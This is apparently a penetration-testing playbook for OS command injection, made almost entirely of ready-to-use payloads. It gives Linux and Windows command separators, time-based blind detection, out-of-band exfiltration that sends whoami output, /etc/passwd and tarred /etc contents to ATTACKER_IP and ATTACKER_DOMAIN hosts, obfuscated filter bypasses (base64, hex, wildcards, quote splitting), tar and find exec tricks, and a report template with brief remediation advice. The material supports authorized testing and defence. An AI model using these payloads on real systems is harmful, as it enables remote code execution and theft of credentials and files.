# OS Command Injection Payloads

## Overview
Command injection occurs when user input is passed unsafely to system shell commands.
This playbook covers injection separators for both Linux and Windows, blind injection
detection using time delays and network callbacks, out-of-band exfiltration, and filter
bypass techniques. Each section includes payloads ready for manual testing and automation.

## Prerequisites
```bash
# On attacker — Kali Linux
sudo apt-get update && sudo apt-get install -y burpsuite ncat

# Out-of-band listener
python3 -m http.server 8080 &

# DNS callback (use Burp Collaborator or interact.sh)
# Or run a simple DNS logger
sudo tcpdump -i eth0 udp port 53 -n &

mkdir -p /workspace/output/TARGET_cmdi
```

---

## Phase 1: Basic Command Separators — Linux

Inject commands using shell metacharacters that chain or substitute commands.

```bash
# Semicolon — execute sequentially regardless of prior command success
; id
; cat /etc/passwd
127.0.0.1; id

# Pipe — pipe stdout of first command to stdin of second
| id
127.0.0.1 | id

# AND operator — execute second command only if first succeeds
&& id
127.0.0.1 && id

# OR operator — execute second command only if first fails
|| id
invalid || id

# Backticks — command substitution (executed first)
`id`
127.0.0.1`id`

# Dollar-parentheses — command substitution (preferred modern syntax)
$(id)
127.0.0.1$(id)

# Newline — treated as command separator in many contexts
%0aid
%0a%0did

# Ampersand — run in background (fire-and-forget)
& id
127.0.0.1 & id &

# Combined payloads for thorough testing
;id;
|id|
`id`
$(id)
;id|
||id;
&&id&&
```

---

## Phase 2: Basic Command Separators — Windows

Windows cmd.exe and PowerShell have different separator behaviors.

```bash
# cmd.exe separators
& whoami
&& whoami
| whoami
|| whoami
127.0.0.1 & whoami
127.0.0.1 && whoami
127.0.0.1 | whoami

# Newline
%0a whoami

# PowerShell separators
; Get-Process
| Out-String
127.0.0.1; whoami

# PowerShell command substitution
$(whoami)

# Variable expansion in double quotes
"$(whoami)"

# cmd.exe variable expansion
%COMSPEC% /c whoami
set a=who&set b=ami&%a%%b%

# For /F command execution
for /F %i in ('whoami') do echo %i

# Combined Windows test payloads
& whoami
&& whoami
| whoami
|| whoami
; whoami
%0a whoami
```

---

## Phase 3: Blind Injection Detection — Time-Based

When output isn't reflected, use time delays to confirm injection.

```bash
# Linux — sleep
; sleep 5
| sleep 5
`sleep 5`
$(sleep 5)
&& sleep 5
|| sleep 5

# Linux — ping (controlled delay based on count)
; ping -c 5 127.0.0.1
| ping -c 10 127.0.0.1

# Windows — ping (timeout-based, ~1 sec per hop)
& ping -n 5 127.0.0.1
&& ping -n 10 127.0.0.1

# Windows — timeout
& timeout /t 5
&& timeout /t 5 /nobreak

# PowerShell — Start-Sleep
; Start-Sleep -Seconds 5

# Measuring response time to confirm injection
# Baseline: curl with timing
time curl -s "http://TARGET/api?host=127.0.0.1"
# With injection: should take ~5 seconds longer
time curl -s "http://TARGET/api?host=127.0.0.1;sleep+5"
time curl -s "http://TARGET/api?host=127.0.0.1%7Csleep+5"
time curl -s "http://TARGET/api?host=127.0.0.1%26%26sleep+5"
```

---

## Phase 4: Out-of-Band (OOB) Exfiltration

Extract command output through DNS, HTTP, or other network channels.

```bash
# HTTP-based exfil — Linux
; curl http://ATTACKER_IP:8080/$(whoami)
; wget http://ATTACKER_IP:8080/$(id|base64) -O /dev/null
| curl http://ATTACKER_IP:8080/?output=$(cat+/etc/passwd|base64|tr+'\n'+'-')
$(curl http://ATTACKER_IP:8080/?d=$(hostname))

# HTTP-based exfil — Windows
& curl http://ATTACKER_IP:8080/%USERNAME%
& powershell -c "Invoke-WebRequest http://ATTACKER_IP:8080/$env:USERNAME"
& certutil -urlcache -split -f http://ATTACKER_IP:8080/%COMPUTERNAME%

# DNS-based exfil (works when HTTP is blocked)
; nslookup $(whoami).ATTACKER_DOMAIN
; dig $(hostname).ATTACKER_DOMAIN
; host $(id|cut -d' ' -f1).ATTACKER_DOMAIN
$(nslookup $(whoami).exfil.attacker.com)

# DNS-based exfil — Windows
& nslookup %USERNAME%.ATTACKER_DOMAIN
& powershell -c "Resolve-DnsName $env:USERNAME.ATTACKER_DOMAIN"

# File-based exfil
; cat /etc/passwd | curl -X POST -d @- http://ATTACKER_IP:8080/exfil
; tar czf - /etc/ | curl -X POST --data-binary @- http://ATTACKER_IP:8080/exfil

# ICMP-based exfil
; ping -c 1 -p $(xxd -p -l 16 /etc/hostname) ATTACKER_IP

# Receiving OOB data on attacker
python3 -c "
from http.server import HTTPServer, BaseHTTPRequestHandler
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print(f'[OOB] {self.path}')
        self.send_response(200); self.end_headers()
    def do_POST(self):
        data = self.rfile.read(int(self.headers['Content-Length']))
        open('/workspace/output/TARGET_cmdi/oob_data.txt','ab').write(data)
        print(f'[OOB-POST] {len(data)} bytes')
        self.send_response(200); self.end_headers()
HTTPServer(('0.0.0.0', 8080), H).serve_forever()
" &
```

---

## Phase 5: Filter Bypass Techniques

Evade common command injection filters and blacklists.

```bash
# Space bypass — Linux
# Using ${IFS} (Internal Field Separator)
;cat${IFS}/etc/passwd
;cat${IFS%%a}/etc/passwd
;{cat,/etc/passwd}
;cat</etc/passwd
;cat$IFS/etc/passwd

# Tab instead of space
;cat%09/etc/passwd

# Brace expansion
;{cat,/etc/passwd}
;{ls,-la,/etc/}

# Keyword bypass — using quotes to break the string
;c'a't /etc/passwd
;c"a"t /etc/passwd
;/b'i'n/ca't' /etc/passwd

# Keyword bypass — using backslash
;c\at /etc/passwd
;wh\oam\i

# Keyword bypass — using wildcards
;/bin/c?t /etc/passwd
;/b??/c?t /e?c/p???wd
;/???/??t /???/??????

# Keyword bypass — variable concatenation
;a=c;b=at;$a$b /etc/passwd
;a=who;b=ami;$a$b

# Keyword bypass — using $() to build commands
;$(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)
;echo 'cat /etc/passwd' | bash

# Hex/Octal bypass
;$(printf '\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64')
;$'\143\141\164' $'\057\145\164\143\057\160\141\163\163\167\144'

# Slash bypass
;cat ${HOME:0:1}etc${HOME:0:1}passwd

# Windows filter bypass
& w"h"o"a"m"i"
& w^h^o^a^m^i
& cmd /c "whoami"
& powershell -enc dwBoAG8AYQBtAGkA   # base64-encoded 'whoami'
& set a=who&& set b=ami&& call %a%%b%
```

---

## Phase 6: Advanced Injection Contexts

Handle injection in non-standard command execution contexts.

```bash
# Injection in file paths
/tmp/;id;.txt
/tmp/$(id).txt

# Injection in environment variables
USER=;id;
PATH=/tmp:$(id):$PATH

# Injection in email addresses (if passed to sendmail/mail)
attacker@evil.com;id

# Injection in filenames (if passed to shell commands)
# Create a file named: ;id;.txt
touch ';id;.txt'

# Injection in cURL/wget URLs
http://evil.com/$(whoami).txt
http://evil.com/%60id%60.txt

# Injection in awk/sed commands
;/e]/{system("id")}
-e '1e id'

# Injection in find commands
-exec id \;
-name "*.txt" -exec cat {} \; -quit

# Injection in tar/zip commands
--checkpoint=1 --checkpoint-action=exec=id
-T- < <(echo '/etc/passwd')

# Automated testing with commix
pip install commix
commix -u "http://TARGET/api?host=127.0.0.1" --batch \
  2>&1 | tee /workspace/output/TARGET_cmdi/commix_results.txt
```

---

## Report Template

```bash
cat > /workspace/output/TARGET_cmdi/report.md << 'RPTEOF'
# Command Injection Assessment — Engagement Report

## Target
- **Application:** http://TARGET
- **Vulnerable Endpoint:** /api/ping?host=
- **OS:** Linux (Ubuntu 22.04) / Windows Server 2022
- **Date:** $(date -u +"%Y-%m-%d %H:%M UTC")

## Injection Points Found

| # | Parameter | Separator      | Blind/Visible | Exfil Method |
|---|-----------|----------------|---------------|--------------|
| 1 | host      | ; (semicolon)  | Visible       | Direct       |
| 2 | filename  | $()            | Blind         | DNS OOB      |
| 3 | email     | \n (newline)   | Blind         | HTTP OOB     |

## Impact
- Remote code execution as www-data user
- Able to read /etc/passwd, /etc/shadow (root escalation possible)
- Outbound HTTP and DNS channels available for data exfiltration

## Proof of Concept
```
GET /api/ping?host=127.0.0.1;id HTTP/1.1
Response: uid=33(www-data) gid=33(www-data)
```

## Recommendations
1. Never pass user input directly to shell commands
2. Use language-native libraries (e.g., Python subprocess with shell=False)
3. If shell execution is required, use strict allowlists for input characters
4. Implement egress filtering to block unauthorized outbound connections
5. Run application processes with minimal OS privileges
RPTEOF

echo "[+] Report saved to /workspace/output/TARGET_cmdi/report.md"
```
